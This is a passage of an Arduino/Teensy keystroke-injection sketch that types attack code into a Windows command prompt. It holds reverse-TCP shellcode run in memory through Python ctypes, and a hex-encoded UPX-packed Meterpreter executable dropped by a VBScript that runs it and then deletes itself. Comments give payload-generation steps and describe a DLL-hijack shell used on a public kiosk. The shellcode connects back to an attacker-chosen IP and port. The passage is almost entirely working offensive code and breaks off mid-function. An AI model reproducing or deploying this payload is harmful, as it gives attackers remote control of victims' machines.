    Keyboard.print("buf += \"\\x01\\xd3\\x8b\\x04\\x8b\\x01\\xd0\\x89\\x44\\x24\\x24\\x5b\\x5b\\x61\\x59\\x5a\\x51\\xff\\xe0\\x58\\x5f\\x5a\\x8b\\x12\\xeb\\x86\\x5d\\x68\\x33\\x32\\x00\\x00\\x68\\x77\\x73\\x32\\x5f\\x54\\x68\"; ");
    Keyboard.print(F("buf += \"\\x4c\\x77\\x26\\x07\\xff\\xd5\\xb8\\x90\\x01\\x00\\x00\\x29\\xc4\\x54\\x50\\x68\\x29\\x80\\x6b\\x00\\xff\\xd5\\x50\\x50\\x50\\x50\\x40\\x50\\x40\\x50\\x68\\xea\\x0f\\xdf\\xe0\\xff\\xd5\\x97\\x6a\\x05\\x68"));
    Keyboard.print(F(iphex));
    Keyboard.print(F("\\x68\\x02\\x00"));
    Keyboard.print(F(porthex));
    Keyboard.print("\\x89\\xe6\\x6a\\x10\\x56\\x57\\x68\\x99\\xa5\\x74\\x61\\xff\\xd5\\x85\\xc0\\x74\\x0c\\xff\\x4e\\x08\\x75\\xec\\x68\\xf0\\xb5\\xa2\\x56\\xff\\xd5\\x6a\\x00\\x6a\\x04\\x56\\x57\\x68\\x02\\xd9\\xc8\\x5f\\xff\"; ");
    Keyboard.print("buf += \"\\xd5\\x8b\\x36\\x6a\\x40\\x68\\x00\\x10\\x00\\x00\\x56\\x6a\\x00\\x68\\x58\\xa4\\x53\\xe5\\xff\\xd5\\x93\\x53\\x6a\\x00\\x56\\x53\\x57\\x68\\x02\\xd9\\xc8\\x5f\\xff\\xd5\\x01\\xc3\\x29\\xc6\\x85\\xf6\\x75\\xec\\xc3\"; ");
    Keyboard.print("memorywithshell = create_string_buffer(buf, len(buf)); ");
    Keyboard.print("shellcode = cast(memorywithshell, CFUNCTYPE(c_void_p)); ");
    
    if (mem == true){
        Keyboard.println("shellcode()"); // execute in memory
    } else {
        Keyboard.print(F("shellcode() > ")); 
        Keyboard.print(F(win_local_target_folder));
        Keyboard.println(F("shell.py")); // write script to file
        delay(200);
        Keyboard.println("exit");
    }
    
    delete(iphex); // free up mem alloc
    delete(porthex);
      
  }
  
  /** Meterpreter Shell in vbscript
  
      creation instructions for minimal size exe:
       1) generate c shellcode using metasploit, place in simple c program as unsigned char buf[]
       
          int main(){
              ﻿int(*func)();
              func = (int(*)()) buf;
              (int)(*func)();
          }
          
      ﻿ 2) wine gcc.exe -s shell.c -o shell.exe
       3) ﻿upx -4 shell.exe
       4) grab hex of shell.exe (hex editor of choice) and place in text file (shell.txt)
       ﻿5) cat shell.txt | sed 's/\(.\{2\}\)/\1 /g' > newshell.txt -- take heed of trailing 00's may need to add if truncated
       
       This could definitely be compressed further by zipping all nulls and incorporating an unpack/unzip function in your vbscript
       though I chose to leave as-is
  **/
  
  void win_vbscriptRevShell(boolean fromcmd)
  {
      delay(1000);
      win_openCmd();
      makeIPHex("vbscript"); // converts ip address into hex; boolean arg true = space delimeter instead of '\x'
      char *iphex = makeIPHex("vbscript"); // converts ip address into hex; boolean arg true = space delimeter instead of '\x'
      char *porthex = makePortHex("vbscript", "met32"); // converts ip address into hex; boolean arg true = space delimeter instead of '\x'
      const char *filename = "shell.vbs";
    
      delay(1000);
       
      Keyboard.print(F("echo hexstr = \"4d 5a 90 00 03 00 00 00 04 00 00 00 ff ff 00 00 b8 00 00 00 00 00 00 00 40 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ")); 
      Keyboard.print(F("00 00 00 00 00 80 00 00 00 0e 1f ba 0e 00 b4 09 cd 21 b8 01 4c cd 21 54 68 69 73 20 70 72 6f 67 72 61 6d 20 63 61 6e 6e 6f 74 20 62 65 20 72 75 6e 20 69 6e 20 44 4f ")); 
      Keyboard.print(F("53 20 6d 6f 64 65 2e 0d 0d 0a 24 00 00 00 00 00 00 00 50 45 00 00 4c 01 03 00 74 ae 13 53 00 00 00 00 00 00 00 00 e0 00 0f 03 0b 01 02 16 00 10 00 00 00 10 00 00 00 "));
      Keyboard.print(F("90 00 00 c0 ab 00 00 00 a0 00 00 00 b0 00 00 00 00 40 00 00 10 00 00 00 02 00 00 04 00 00 00 01 00 00 00 04 00 00 00 00 00 00 00 00 c0 00 00 00 10 00 00 00 00 00 00 "));
      Keyboard.print(F("03 00 00 00 00 00 20 00 00 10 00 00 00 00 10 00 00 10 00 00 00 00 00 00 10 00 00 00 00 00 00 00 00 00 00 00 00 b0 00 00 d8 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "));
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 88 ad 00 00 18 00 00 00 00 00 "));
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 55 50 58 30 00 00 00 00 00 "));
      Keyboard.print(F("90 00 00 00 10 00 00 00 00 00 00 00 02 00 00 00 00 00 00 00 00 00 00 00 00 00 00 80 00 00 e0 55 50 58 31 00 00 00 00 00 10 00 00 00 a0 00 00 00 0e 00 00 00 02 00 00 "));
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 40 00 00 e0 55 50 58 32 00 00 00 00 00 10 00 00 00 b0 00 00 00 02 00 00 00 10 00 00 00 00 00 00 00 00 00 00 00 00 00 00 40 00 00 "));
      Keyboard.print(F("c0 33 2e 30 38 00 55 50 58 21 0d 09 02 04 ed 38 35 fb 56 f6 f2 5b ce 83 00 00 a4 0b 00 00 00 1e 00 00 26 01 00 72 9d f9 ff ff 55 89 e5 53 83 ec 34 a1 64 30 40 00 85 "));
      Keyboard.print(F("c0 74 1c c7 44 24 08 00 07 04 b6 db 7e 9f 02 04 24 0e ff d0 24 0c 0b 10 11 26 7d df ed fe e8 01 00 0b 24 50 05 04 64 04 05 44 c7 45 f0 22 8d 6d 5d fb b6 06 89 34 10 "));
      Keyboard.print(F("a1 40 21 22 08 0c 0f f4 3f 36 f2 d7 06 08 48 04 50 40 50 3c 0a cc a1 30 50 df 7d ff 7e 6d 75 4a 0d d4 8b 15 44 32 10 0c 06 7c 83 e4 f0 dd fb fd 76 07 08 c4 19 dc 8b "));
      Keyboard.print(F("48 08 a1 3e 08 04 fb 7b d7 be a1 40 89 47 1b 03 88 89 c3 22 e4 89 1c 0e 7b 7b 17 fb 0b 2c a3 43 24 8b 1d f8 60 09 8b 43 10 28 80 1d 8b 3d 0a ec 6c 19 43 30 13 27 bc "));
      Keyboard.print(F("1d 32 50 e9 04 00 7a 90 0f 14 bb df 6e ed 8b 45 08 7c 01 3d 91 13 c0 77 3b 3d 8d 06 72 4c 11 46 08 c2 bb 01 18 20 04 28 bb 37 f7 7f 3a f4 83 f8 01 0f 84 ed 0d d3 0f "));
      Keyboard.print(F("85 9a 07 31 c0 fc bd bb fd 83 c4 14 5b c9 c2 29 3d 94 3a 74 4d 3d 96 06 18 3d 93 60 cf df df 75 e1 eb b5 90 3d 05 10 3d 3d 1d d0 54 ac e1 61 2f 07 54 74 64 92 b3 14 "));
      Keyboard.print(F("ee be bb 10 82 b8 ff 00 eb a5 90 31 db ab 01 2d 90 ed 0e 64 c0 35 0b 4a 86 84 79 ec 0b 16 cc 2b 18 39 34 54 b6 2c e6 12 16 12 46 d9 7c 6c 59 ca 0e c8 1b 62 1b 2d fb "));
      Keyboard.print(F("24 ac 09 85 db 75 0a 59 e1 70 58 c3 12 1e 2e 66 5b 5a da 0d 7f 6e 18 2e 35 ff 15 f0 a7 e8 7c fd 2b 90 c1 1e c9 17 70 17 64 16 ec ed c2 fe 08 61 0f c9 ff e0 3f 0f 67 "));
      Keyboard.print(F("bc 6c e4 fc 60 90 4f 00 30 95 34 7b 18 bf 86 52 2f 65 97 13 30 29 0b 3c 33 da 60 3c 9d 16 11 08 88 40 06 58 f7 8e 17 01 8b 0d 4c 33 85 c9 74 31 12 29 42 73 53 f6 1d "));
      Keyboard.print(F("2a 2b 37 42 09 27 32 76 f6 c3 db 3a c9 c3 b8 78 eb a7 90 07 e2 8b 81 7c dd 00 51 31 25 48 4b c8 d9 db 2c 83 48 8d 76 00 43 e7 ae 74 6a 8d fe 22 09 01 3a 18 f6 9c e3 "));
      Keyboard.print(F("\" > "));
      Keyboard.print(F(win_local_target_folder)); // location where script will be saved/run
      Keyboard.println(filename);
      
      Keyboard.print(F("echo hexstr = hexstr ^& \"0c 00 20 ca 07 28 ef 8d 9b 5e d8 9a 0c e4 03 74 04 3f 16 8b 55 e6 18 8d 18 85 54 7d c9 b1 c9 70 ad 71 38 54 b8 5f 7c 3d 5b b1 ef 6e c9 cf 34 3d 40 fd 02 74 0a c7 05 "));
      Keyboard.print(F("08 46 ec 5b 73 23 47 0e 12 48 74 3f 30 b1 bf db 0b 6d 34 67 bb 14 70 1f 81 fb 05 74 e4 9e ed ea 76 43 8b 03 b3 02 02 c3 04 15 75 ed 6f 48 5b c2 31 5c 10 e9 16 95 5c "));
      Keyboard.print(F("23 60 89 ac 7f 0c b6 b4 fd cf bc 87 9c 9c 58 89 c2 35 20 20 c7 9d 0a dc dc c6 fb 9d 31 d0 a9 0b aa a4 34 24 0f a2 8d 5b cc 7d b6 98 0b 5c 0e f6 c6 ca f6 21 5b f7 07 "));
      Keyboard.print(F("83 0d 34 ac 01 0b 80 02 f7 c2 1d 9b ec 39 ec 80 00 0e 04 00 29 08 0e 43 9a 0f 19 02 10 81 e2 04 db c3 9f ec 20 f6 c1 29 40 80 e5 20 75 30 7b 80 6b 3d 1f 7b f7 7e 06 "));
      Keyboard.print(F("76 1e 79 0d 85 d2 78 23 38 40 74 0b 81 38 73 1f 62 2c 2e 90 5b c7 0e 80 b6 db 05 7b b0 c4 1a 33 eb d1 df db e3 e7 0b b3 de 70 56 70 10 8d 75 0c 89 34 40 9a f5 81 c2 "));
      Keyboard.print(F("89 5c c1 57 17 00 3e a1 fd 8c 41 34 68 29 0a fc 89 74 1b 34 ba 6f b0 dc 1a ce 04 04 0c 4b 57 f8 6f dc fa 4c 4c eb 89 d6 a7 75 0b 8d 65 f4 5b 5e 5f 6c 01 f7 c5 33 4f "));
      Keyboard.print(F("1c 47 65 c8 37 05 4a 0f 1c 89 4d 34 0b 6f a8 46 58 68 0b 48 8b 0c 4b 88 8c dc f1 85 b6 15 e5 c6 74 04 04 6f 8d 55 e4 36 63 6c cc 2e 8b 40 1b d4 39 42 73 6e b0 b7 8d "));
      Keyboard.print(F("89 55 c0 41 4c be 36 42 dc 42 c3 bd 89 df f3 a4 3d 65 fe 84 40 1d b6 67 da 51 7b d9 41 1e e4 f1 63 d8 b0 84 40 3a a4 47 31 0c c3 5e 3e 0d 03 20 1f f6 a4 7b b3 fb 80 "));
      Keyboard.print(F("05 4c e3 2c a1 38 c1 36 3a 0c 4b 67 0a 55 2c 3f b7 fd f0 1a a8 13 2d b8 14 31 08 2d 04 f8 fd d9 b7 86 07 7e dd bb 09 0b 7e 61 8b 3d 0a 85 ff 2d 14 f8 5e 1b 8b 35 18 "));
      Keyboard.print(F("09 f6 53 a3 fb 0a 5c 30 fc 14 73 b6 be c0 20 7d e0 e4 ef d7 ed 17 72 f0 8b 10 03 13 e3 e0 b9 e2 89 fa 7b 75 d8 b3 85 98 9a 08 2a 72 dd 74 90 6c ee 85 b7 14 1c 46 6c "));
      Keyboard.print(F("13 bb 20 08 0f 13 c0 d6 e4 6e 0c 75 ae 41 6e a7 06 08 c3 27 9b fb ea 85 02 93 3c 0c 0f 83 4a 15 ed b7 6d 5f b8 6b 03 26 8b 88 b1 0a 8b 53 5b c1 f2 f6 dd e2 ff 6b 83 "));
      Keyboard.print(F("fa 10 74 46 04 20 74 79 08 61 e1 5d a2 01 2c e4 00 81 44 04 06 8d c7 3f a4 e8 90 0f b6 38 f7 c7 56 0b c3 3f f6 ee 81 cf 00 50 29 cf 81 ef bf 34 37 89 75 e4 eb 2c f3 "));
      Keyboard.print(F("df b7 1f 6e 0f b7 23 7b 75 61 1d 89 f9 81 e9 1f 01 b8 79 be 85 f1 b6 e4 64 61 23 75 2b b9 fb 76 cc 70 33 ec e5 eb 1c fa 29 ca 81 ea 2c 1b 16 59 18 f2 02 e4 1d c6 7b "));
      Keyboard.print(F("02 3f 82 5c 39 d8 0f 87 38 b7 06 8e 6b ec 75 24 9d 84 00 b9 33 56 20 49 77 98 c5 fa c3 b4 e5 1e dc 41 9f 48 21 fe ca 1a 47 30 b6 71 ac 35 0f 8d 50 a2 15 18 40 e1 c3 "));
      Keyboard.print(F("8a f1 49 e9 c3 9b 1d a4 1b ce ef 85 1b bc fb ff 74 22 3e 74 0c f7 ff 14 9d 11 63 1d 7b e0 4b 75 f6 70 18 5e 02 98 6d c3 78 7f e9 06 fb eb 02 0e 8d 43 01 8b 14 85 24 "));
      Keyboard.print(F("b1 30 0c 6e 9d f0 eb c8 1b bd 3c e0 cd 58 e0 45 d2 04 3f 0d 8e 14 81 47 0c eb 93 90 3f 9b a1 44 b5 c2 c6 31 6a 75 07 9c f8 f5 29 7b db 13 d8 65 48 50 b5 54 51 8d 60 "));
      Keyboard.print(F("1d 88 df 07 63 61 2a fb 03 d6 5c 52 89 c6 07 64 f0 42 73 74 34 0c 62 67 e8 89 34 24 1d b0 0e 76 42 5b 08 f1 d7 40 6c 50 d6 61 cb 82 54 df 6e 08 e3 de e4 c9 f1 8b 5d "));
      Keyboard.print(F("fc 63 07 0c 9c c0 57 43 fb 36 14 d3 30 37 05 03 f6 4e 76 d8 ab 89 43 59 94 50 a1 93 14 b7 03 8b b5 1c 9c 6e 53 54 eb a9 b0 87 70 16 18 a2 4f 5d 08 72 26 cc 10 e4 09 "));
      Keyboard.print(F("0b e3 15 97 0a 37 46 d2 8e 8b 02 f8 3b eb 42 d6 bd c0 6f eb 08 39 d9 74 1e 9e 8b 42 08 37 f1 62 81 ed 61 07 52 b7 8b 48 80 4a db ac 3b 61 07 0b 1c 22 eb db 38 a3 a5 "));
      Keyboard.print(F("81 61 30 7b d0 eb dd fb ab 71 0c 76 3b 78 3e 72 14 b2 75 05 2b 08 e8 9d 1a 63 b1 c3 1f 0e aa 48 11 3e 60 ef 15 ac 08 00 58 74 50 eb d0 62 cd 0e d6 bb cd 74 13 23 10 "));
      Keyboard.print(F("\" >> "));
      Keyboard.print(F(win_local_target_folder)); // location where script will be saved/run
      Keyboard.println(filename);
      
      Keyboard.print(F("echo hexstr = hexstr ^& \"1b db 84 cd 44 d7 7c 85 de 3b 25 64 90 ae 81 e4 74 90 07 ec e8 20 27 07 19 f4 00 61 18 83 0c 32 c8 14 1c 04 0c 0d 36 c8 20 10 d0 3f b8 32 c8 20 83 07 c0 c4 dc c8 20 "));
      Keyboard.print(F("83 0c d8 b4 d4 20 83 0c 32 bc cc b0 df c7 84 c8 c8 2f e8 b8 d2 13 7c 78 22 18 f4 f6 90 dd 88 1b 02 2c f6 26 1c 0b 08 00 9b ea 1e 02 fc e8 89 05 60 a5 d2 64 8b 1b 94 "));
      Keyboard.print(F("ed 8b 52 30 02 0c 41 72 28 6b fe ff 0b 7c 4a 26 31 ff f9 ac 3c 61 7c 02 2c 20 c1 cf 0d 01 c7 e2 f0 52 57 e0 06 6f d4 1d 1b 42 3c 01 f9 40 78 2f d0 60 6b 91 4a 08 50 "));
      Keyboard.print(F("15 e6 58 20 01 ff 63 b1 ff d3 e3 3c 49 8b 34 8b 01 d6 35 2f 38 e0 75 f4 03 7d f8 3b 7d 97 ed cb f6 24 75 e2 58 23 24 66 8b 0c 4b 08 1c 8b 04 ff ff 5d 6c 29 d0 40 24 "));
      Keyboard.print(F("5b 5b 61 59 5a 51 ff e0 58 5f 5a 8b 12 eb 86 5d 06 fe ff ed 68 33 32 8e 68 77 73 32 5f 54 68 4c 77 26 07 ff d5 b8 90 eb d7 6d bf c4 29 c4 04 68 29 80 6b 00 0f 50 00 "));
      Keyboard.print(F("40 01 6f f1 bf 7d 68 ea 0f df e0 0e 97 6a 05 68 "));
      
      Keyboard.print(F(iphex)); // remote ip 
      Keyboard.print(F(" 68 9c "));
      Keyboard.print(F(porthex)); // remote port
      
      Keyboard.print(F(" 89 dd b5 42 ff e6 6a 10 56 57 68 99 a5 0d 19 9f 0c ff 4e de 7d fb 0b 0e ec 68 f0 b5 a2 56 0f "));
      Keyboard.print(F("6a 00 6a 04 1c 02 d9 c8 5f 6f 5b ab df 0c 8b 36 6a 40 68 1e 59 56 16 68 58 a4 c3 5a b4 db 53 e5 12 93 53 0a 1f 20 23 61 2b f1 01 c3 29 c6 ea 3c c3 31 0d 44 60 61 00 "));
      Keyboard.print(F("8f 9a b4 aa 2a 0b 02 9f 00 47 11 91 8c 6c ff ff ff ff 69 62 67 63 63 5f 73 5f 64 77 32 2d 31 2e 64 6c 6c 00 5f 5f 72 65 67 69 73 74 65 72 5f 66 72 61 3f db ce fe 6d "));
      Keyboard.print(F("65 5f 69 6e 66 6f 28 6a 22 32 23 4a 76 5f 52 c0 76 ff 60 25 43 6c 61 73 73 65 73 37 64 65 39 fe db 56 3c 00 e0 cd 4d 0a 67 77 20 72 75 6e 74 69 fb ff db df 17 20 66 "));
      Keyboard.print(F("61 69 6c 75 2b 3a 0a 00 20 20 56 69 72 74 75 61 6c 51 75 35 76 f9 76 6c 79 18 65 64 06 6f 72 20 25 62 79 4a b7 b5 76 fb 73 20 61 74 02 64 64 2d 64 13 70 b3 df de fe "));
      Keyboard.print(F("b7 33 55 6e 6b 6e 6f 77 6e 20 70 77 75 64 6f 56 65 6c 6f 63 6d df ee 6e 26 69 6f 11 72 6f 74 0b 6f 6c 20 76 4e 73 b5 43 d9 ed 10 46 2e 0a 33 62 69 61 55 95 0d b9 2b "));
      Keyboard.print(F("7a 65 00 83 a8 48 46 c0 7f 7b b0 14 07 01 7a 52 03 7c 08 01 1b 0c 04 04 88 be a1 70 4b 70 20 13 ab 9c d2 ff ff 8b 4c 76 ff ff 20 41 0e 08 85 02 42 0d 05 02 78 0a c5 "));
      Keyboard.print(F("23 41 0b 0e 64 db 01 f5 04 d3 23 43 75 11 e6 80 c6 22 44 31 5f 1d 48 f7 bd 5b 03 0c 3b 1e 5a 96 47 d9 ec 3a 33 3b cc da 19 55 b6 e4 40 55 00 aa 2a 19 55 46 55 95 8c "));
      Keyboard.print(F("d9 03 0a 4a f8 62 11 cb 46 76 1b 00 44 63 11 00 4d d3 34 db 24 61 03 3c 54 62 72 86 34 4d d3 34 98 b4 cc ea f8 4d d7 0d d6 0a 5b 1a 07 2a 03 3a 48 34 4d d3 34 5a 64 "));
      Keyboard.print(F("6c 76 82 d3 34 4d d3 8a 94 9e a6 b0 36 a0 2c 58 ba 3f 73 00 50 d8 04 44 60 03 5b 91 1d b2 00 14 60 03 00 81 8c aa 2a 9b 00 46 15 9f ac 13 54 55 19 10 bf bf a0 aa 2c "));
      Keyboard.print(F("00 19 80 40 00 05 17 88 ba 1c 03 20 44 04 70 ca 42 55 95 03 00 76 15 ab a8 be b0 50 fe ff 97 20 63 44 65 6c 65 74 65 43 72 69 74 69 63 61 6c 53 65 63 02 ba 99 80 1a "));
      Keyboard.print(F("16 45 6e a0 6f 53 66 e1 15 78 10 50 72 6f 63 b6 bf 6d 25 93 0c 47 37 4c 61 73 74 45 72 10 72 b1 ed db c7 0d 4d 6f 64 75 4c 48 61 6e 64 05 41 11 dd 22 01 7d 2b 41 c3 "));
      Keyboard.print(F("0f 49 6e ca 4a 40 cd 4d 4c 70 57 d8 b7 95 7d 4c 65 61 76 15 08 74 55 6e 68 4e 80 fb db da 64 79 74 70 16 46 69 6c 99 da ad bb 01 57 6c 73 60 56 2e 75 65 0c cc 75 b3 "));
      Keyboard.print(F("80 4b 6e 74 3c 0f ba ed 05 94 5b e3 6d eb e4 db f7 df 7e 5f 5f 67 32 6d 61 69 6e 61 72 67 73 0e 70 02 65 6f 3b f6 da 6e 76 2c 6d 0d 66 6d c3 65 0b ae bd b7 b7 73 28 "));
      Keyboard.print(F("5f 61 70 11 74 79 70 0f 7c f9 05 6b 6e 73 07 80 62 05 2e 0e d9 ae f0 cc 25 30 61 62 03 10 61 74 18 ed da d6 ba c5 6c f9 07 66 f9 1c 66 77 b4 b7 ed ce d9 07 73 69 67 "));
      Keyboard.print(F("\" >> "));
      Keyboard.print(F(win_local_target_folder)); // location where script will be saved/run
      Keyboard.println(filename);
      
      Keyboard.print(F("echo hexstr = hexstr ^& \"79 6c 07 76 66 70 10 fc b7 27 2c 5f 66 89 50 45 03 4c 01 08 00 74 ae 13 53 17 d5 ff 21 9d e0 00 0f 03 0b 01 02 16 00 2e 75 17 aa 5c 1a 03 81 6c 12 07 10 43 84 21 c2 "));
      Keyboard.print(F("03 7e 7f 95 0b c2 3d 0b 17 f8 3b 84 08 13 15 00 90 0c 6f 36 b6 3d ab 07 15 03 10 20 2b 04 3a 66 c9 62 07 06 00 0a 50 b6 5d 90 cd 28 00 80 02 18 13 8d ac eb 46 00 b0 "));
      Keyboard.print(F("57 74 14 22 3e c3 80 00 2e 2b 1f b8 08 11 ef 39 2e 90 eb c5 d7 2d 7c 5b 42 30 60 2e 64 55 61 0b 50 e4 09 73 54 bd fb 8d c0 90 ef ec 0f 0d 60 c0 2e 72 28 14 27 30 a0 "));
      Keyboard.print(F("9f b0 43 33 27 30 40 2e 65 68 22 66 b3 8f a5 d4 10 27 73 1c 58 30 72 27 62 b4 00 1b b6 b0 af 78 04 50 1f 00 fa a7 08 93 6d 30 77 69 43 56 de cf 85 7d c3 16 27 40 43 "));
      Keyboard.print(F("52 54 0b f0 1c 41 11 2b cf 77 c4 8e 05 ec db 00 27 74 6c 77 e2 b9 aa 22 e6 19 27 d8 0b 98 23 f6 00 27 1b 00 00 68 bb 00 8a 81 03 24 00 00 00 ff 00 00 00 00 00 00 00 "));
      Keyboard.print(F("60 be 15 a0 40 00 8d be eb 6f ff ff 57 83 cd ff eb 10 90 90 90 90 90 90 8a 06 46 88 07 47 01 db 75 07 8b 1e 83 ee fc 11 db 72 ed b8 01 00 00 00 01 db 75 07 8b 1e 83 "));
      Keyboard.print(F("ee fc 11 db 11 c0 01 db 73 ef 75 09 8b 1e 83 ee fc 11 db 73 e4 31 c9 83 e8 03 72 0d c1 e0 08 8a 06 46 83 f0 ff 74 74 89 c5 01 db 75 07 8b 1e 83 ee fc 11 db 11 c9 01 "));
      Keyboard.print(F("db 75 07 8b 1e 83 ee fc 11 db 11 c9 75 20 41 01 db 75 07 8b 1e 83 ee fc 11 db 11 c9 01 db 73 ef 75 09 8b 1e 83 ee fc 11 db 73 e4 83 c1 02 81 fd 00 f3 ff ff 83 d1 01 "));
      Keyboard.print(F("8d 14 2f 83 fd fc 76 0f 8a 02 42 88 07 47 49 75 f7 e9 63 ff ff ff 90 8b 02 83 c2 04 89 07 83 c7 04 83 e9 04 77 f1 01 cf e9 4c ff ff ff 5e 89 f7 b9 46 00 00 00 8a 07 "));
      Keyboard.print(F("47 2c e8 3c 01 77 f7 80 3f 01 75 f2 8b 07 8a 5f 04 66 c1 e8 08 c1 c0 10 86 c4 29 f8 80 eb e8 01 f0 89 07 83 c7 05 88 d8 e2 d9 8d be 00 80 00 00 8b 07 09 c0 74 3c 8b "));
      Keyboard.print(F("5f 04 8d 84 30 00 a0 00 00 01 f3 50 83 c7 08 ff 96 3c a0 00 00 95 8a 07 47 08 c0 74 dc 89 f9 57 48 f2 ae 55 ff 96 40 a0 00 00 09 c0 74 07 89 03 83 c3 04 eb e1 ff 96 "));
      Keyboard.print(F("50 a0 00 00 8b ae 44 a0 00 00 8d be 00 f0 ff ff bb 00 10 00 00 50 54 6a 04 53 57 ff d5 8d 87 9f 01 00 00 80 20 7f 80 60 28 7f 58 50 54 50 53 57 ff d5 58 8d 9e 00 f0 "));
      Keyboard.print(F("ff ff 8d bb 69 ad 00 00 57 31 c0 aa 59 49 50 6a 01 53 ff d1 61 8d 44 24 80 6a 00 39 c4 75 fa 83 ec 80 e9 04 65 ff ff eb 1a 56 be 04 70 40 00 fc ad 85 c0 74 0d 6a 03 "));
      Keyboard.print(F("59 ff 74 24 10 e2 fa ff d0 eb ee 5e c2 0c 00 00 a0 ad 40 00 a3 ad 40 00 20 50 40 00 a4 ad 40 00 00 00 00 00 00 00 00 00 00 00 00 00 68 ad 40 00 00 00 00 00 00 00 00 "));
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "));
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 60 b0 00 00 3c b0 00 00 00 00 00 00 00 00 00 00 00 "));
      Keyboard.print(F("00 00 00 6d b0 00 00 58 b0 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 78 b0 00 00 86 b0 00 00 96 b0 00 00 a6 b0 00 00 b4 b0 00 00 c2 b0 00 00 "));
      Keyboard.print(F("00 00 00 00 d0 b0 00 00 00 00 00 00 4b 45 52 4e 45 4c 33 32 2e 44 4c 4c 00 6d 73 76 63 72 74 2e 64 6c 6c 00 00 00 4c 6f 61 64 4c 69 62 72 61 72 79 41 00 00 47 65 74 "));
      Keyboard.print(F("50 72 6f 63 41 64 64 72 65 73 73 00 00 56 69 72 74 75 61 6c 50 72 6f 74 65 63 74 00 00 56 69 72 74 75 61 6c 41 6c 6c 6f 63 00 00 56 69 72 74 75 61 6c 46 72 65 65 00 "));
      Keyboard.print(F("00 00 45 78 69 74 50 72 6f 63 65 73 73 00 00 00 5f 69 6f 62 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "));
      Keyboard.print(F("\" >> "));
      Keyboard.print(F(win_local_target_folder)); // location where script will be saved/run
      Keyboard.println(filename);
      
      Keyboard.print(F("echo hexstr = hexstr ^& \"00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "));
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "));
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "));
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 "));
      Keyboard.print(F("00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00"));
      Keyboard.print(F("\" >> "));
      Keyboard.print(F(win_local_target_folder)); // location where script will be saved/run
      Keyboard.println(filename);
      
      // split the hex string into an array, rebuild into a binary executable
      Keyboard.print(F("echo ﻿hexarr = Split(hexstr) : "));
      Keyboard.print(F("ReDim binarr(Ubound(hexarr)) : "));
      Keyboard.print(F("For i = 0 To Ubound(hexarr) : "));
      Keyboard.print(F("binarr(i) = Chr(CInt(\"&h\" ^& hexarr(i))) : "));
      Keyboard.print(F("Next : "));
      Keyboard.print(F("binstr = Join(binarr, \"\") : "));
      Keyboard.print(F("Set objFSO=CreateObject(\"Scripting.FileSystemObject\") : "));
      
       // write the created executable to file
      Keyboard.print(F("outFile=\""));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.print(F(win_vbscript_file_name));
      Keyboard.print(F("\" : Set objFile = objFSO.CreateTextFile(outFile,True) : "));
      Keyboard.print(F("objFile.Write binstr : "));
      Keyboard.print("objFile.Close >> ");
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(filename);
       
       // run the vbscript to create the exe
      delay(400);
      Keyboard.print(F("cscript "));
      Keyboard.print(F(win_local_target_folder));
      Keyboard.println(F(filename));
      
      if (fromcmd) { // not using a scheduled task, run the reverse shell exe from cmd window
        delay(2000);
        Keyboard.print(F("start /B "));
        Keyboard.print(F(win_local_target_folder));
        Keyboard.println(win_vbscript_file_name);
        delay(2000);
        Keyboard.println("cls");
      } 
      
      // delete vbs file
      win_deleteFile(win_local_target_folder, filename);
      win_closeWindow();
     
      delete(iphex);
      delete(porthex);
  }
  
  /** 
      This function is currently not used in the sample OS script 
      
      This was a recent addition to the Teensy sketch which I used to demonstrate service dll hijacking on a public kiosk 
      It currently does not rely on any file transfer and creates the reverse tcp shell DLL via the cmd line using your pre-defined remote IP/port
      There are two additional function-specific parameters that must be set (dll file name and dll target folder) as these are going to vary. You may choose to move these to the global vars
      
      All this function does is drop the DLL in the designated folder; you can then call win_restartWS() to reboot the machine (if targeting auto-start service + DLL hijack)
  **/
  
    void win_dllShell(void)
  {
      delay(1000);
      win_openCmd();
      makeIPHex("vbscript"); // converts ip address into hex; boolean arg true = space delimeter instead of '\x'
      char *iphex = makeIPHex("vbscript"); // converts ip address into hex; boolean arg true = space delimeter instead of '\x'
